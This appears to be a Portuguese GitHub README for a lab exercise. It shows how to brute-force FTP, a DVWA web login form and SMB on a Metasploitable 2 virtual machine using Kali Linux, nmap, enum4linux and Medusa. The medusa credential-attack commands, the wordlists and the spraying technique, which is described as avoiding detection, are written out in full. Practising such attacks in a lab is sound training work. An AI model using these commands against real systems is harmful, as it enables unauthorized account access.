# desafio-seguranca-medusa
Laboratório de auditoria de segurança com Kali Linux, Medusa e ambientes vulneráveis.
  Após a instalação das MVs Kali Linux e Matesplotable.2, é necessário ajustá-las para uma rede interna onde elas se comuniquem entre si. Para isso, na tela inicial do VirtualBox, selecione uma das máquinas, clique em Configurações, depois em Rede e, na seção Adaptador, onde diz "Ligado a", selecione Placa de rede exclusiva de hospedeiro (Host-only).

VirtualBox > Máquina Virtual > Configurações > Rede > Adaptador > Ligado a > Host Only

IMG: KALIHOST <img width="1847" height="872" alt="Kali host" src="https://github.com/user-attachments/assets/05281c91-a0eb-404c-9796-e4a1b4d2e2b4" /> 
E IMG:MATESPLOTABLEHOST <img width="1842" height="867" alt="Matesplotable host" src="https://github.com/user-attachments/assets/e43abe0e-c2cc-4476-b7f5-1e8ed574d5cd" />

Depois, repita o processo com a outra máquina, garantindo que ambas estejam conectadas uma à outra.

A máquina Matesplotable será nossa máquina-alvo, então nela digitamos o comando ifconfig para extrairmos seu IP

IMG:IPms <img width="720" height="496" alt="IPms" src="https://github.com/user-attachments/assets/58efa33e-a4bc-4467-a630-0bb7de5b4818" />

Com esta informação, conferimos se as máquinas estão se comunicando entre si no terminal Kali Linux com o comando:

ping -c 3 IP_DO_MATESPLOTABLE

Se retornar os 3 pacotes sem erro, confirmamos a conexão entre as máquinas.

IMG: IP_ping_kali<img width="532" height="317" alt="IP_ping_kali" src="https://github.com/user-attachments/assets/8bdbdf87-c85a-48e4-b884-826e49fb5fe5" />


## Execução de ataque Brute Force em FTP ##

1ª Etapa é a enumeração, para ver quais serviços estão disponíveis no sistema-alvo

no terminal kali utilizar o comando:

nmap -sV -p 21,22,80,445,139 IP-DO-MATESPLOTABLE

Este comando irá escanear as portas 21,22,80,445 e 139 do alvo, que são portas muito comuns de serviços FTP,SSH,HTTP e SMB.

IMG:PRINT05 <img width="768" height="422" alt="Print05" src="https://github.com/user-attachments/assets/b877ce96-afbd-41c1-a903-7792fba12f7d" />

Com isso podemos ver quais portas estão abertas e suas respectivas versões.

Para confirmar que o nosse serviço FTP está realmente ativo, vamos tentar acessá-lo diretamente pelo terminal:

ftp IP_DO_MATESPLOTABLE

Se retornar uma solicitação de login e senha confirma nossa conexão, porém não sabemos o login e a senha, ainda.

IMG: Print06 <img width="322" height="212" alt="print06" src="https://github.com/user-attachments/assets/1237bb7c-393c-4185-9875-87fe85c803ea" />

Para tentar descobrir o login e a senha, utilizaremos o ataque de força bruta com a ferramenta Medusa do kali Linux.

Primeiramente precisaremos criar duas listas, uma com possíveis nomes de usuários e outra com possíveis senhas de acesso.

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

echo -e "12345\npassword\nqwerty\nmsfadmin" > pass.txt

Agora com as listas criadas, iremos realizar nosso ataque utilizando o Medusa

medusa -h IP_DO_MATESPLOTABLE -U users.txt -P pass.txt -M ftp -t 6

IMG: Print07 <img width="1266" height="555" alt="Print07" src="https://github.com/user-attachments/assets/2bafd9db-42dc-48b0-b7a7-a627922ef5b2" />

Note que conseguimos ver uma combinação com a descrição "SUCCESS", demonstrando o sucesso do ataque.

Agora podemos testa novamente o comando ftp

ftp IP_DO_MATESPLOTABLE

E preenches com o login e senha descobertos:

IMG: Print08 <img width="351" height="252" alt="Print08" src="https://github.com/user-attachments/assets/f755b746-7183-422c-b346-54ed924fac8e" />

###Ataque Brute Force com Medusa bem sucedido!! ###

**###Ataque com Simulação de tentativas em formulário web(DVWA) ###**

Agora, vamos tentar automatizar um sistema de tentativas de login e senha em um formulário de login, explorando quaisquer vulnerabilidades encontradas.

1º Passo: No navegador buscar por:

IP_DO_MATESPLOTABLE/dvwa/login.php

IMG: print001<img width="1225" height="456" alt="print001" src="https://github.com/user-attachments/assets/5d615354-d0dc-4ac2-a764-a6638d157dc7" />

Agora, acessamos a barra do desenvolvedor que pode ser acessada com diferentes comandos dependendo da máquina. No meu caso:

Ctrl+shift+i

Agora, após clicar na aba Network tenta-se realizar um login com valores quaisquer, buscando o erro.

Na barra de desenvolvedor acessar: POST>Request ;Descobrindo agora os parametros utilizados no site em questão.

IMG: Print002 <img width="1917" height="877" alt="Print002" src="https://github.com/user-attachments/assets/68e65817-09d1-4a6c-98b6-4d025e7a94d8" />

Também nota-se que a resposta para o login incorreto é : 'Login Failed', que será utilizado como parametro de erro para o Medusa posteriormente.

# Automação

Primeiramente, criaremos duas listas: uma com nomes de usuários possíveis e outra com senhas possíveis, chamadas de wordlists.Utilizando os comandos:

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

echo -e "12345\npassword\nqwerty\nmsfadmin" > pass.txt

Agora o comando medusa para a simulação de logins:

medusa -h IP_DO_MATESPLOTABLE -U users.txt -P pass.txt -M http \ -m PAGE:'/dvwa/login.php' \ -m FORM: 'username=^USER^&password=^PASS^&Login=Login' \ -m 'FAIL=Login failed' -t 6

IMG: Print003 <img width="1445" height="852" alt="Print003" src="https://github.com/user-attachments/assets/eb0a6be9-c605-4ca9-8eef-ae1e6cbed1c6" />

Note que após várias tentativas falhas, o medusa retornou também uma lista com várias possibilidades de logins com sucesso, que podemos utilizar para logar no formulário do site em questão.

Obs: Caso o login não funcione, repita o comando Medusa que ela gerará uma nova lista de opções de login.

IMG:Print004 <img width="1224" height="807" alt="print004" src="https://github.com/user-attachments/assets/5332beef-27e9-49a9-b74f-7d0b44128e1b" />

###Ataque bem sucedido###

###Ataque password spraying em SMB###

Nesse modo estaremos testando senhas comuns para diferentes usuários, evitando sermos descobertos por tentativas excessivas de login.

Primeira Etapa: Enumeração de usuários

enum4linux -a 192.168.56.101 | tee enum4_output.txt

img: print005 <img width="906" height="814" alt="print005" src="https://github.com/user-attachments/assets/b5ef3ca9-839b-471a-92f8-9e8b6bcb147e" />

Isso nos trás várias informações, com o comando:

less enum4output.txt

podemos navegar entre as informações

img: print006<img width="1118" height="830" alt="print006" src="https://github.com/user-attachments/assets/10989329-d45f-4fbf-aef4-b6a2214c9c1e" />


Podemos encontrar uma lista com vários nomes de usuários.

# Agora vamos criar uma wordlist com os nomes dos usuários:

echo -e "user\nmsfadmin\nservice" > smb_users.txt

#Criar a word list de senhas com password-spraying

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

#Ataque com Medusa

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

IMG: print007<img width="1286" height="501" alt="print007" src="https://github.com/user-attachments/assets/e241761d-8e5b-4ce1-a8ab-0e8847a6b684" />


Note que após algumas tentativas foi possível encontrar uma combinação com acesso permitido

##Provando que o acesso é real##



smbclient -L //192.168.56.101 -U msfadmin

img: print008<img width="762" height="372" alt="print008" src="https://github.com/user-attachments/assets/502c0497-40cf-429b-88a2-e32a4dbadcb1" />

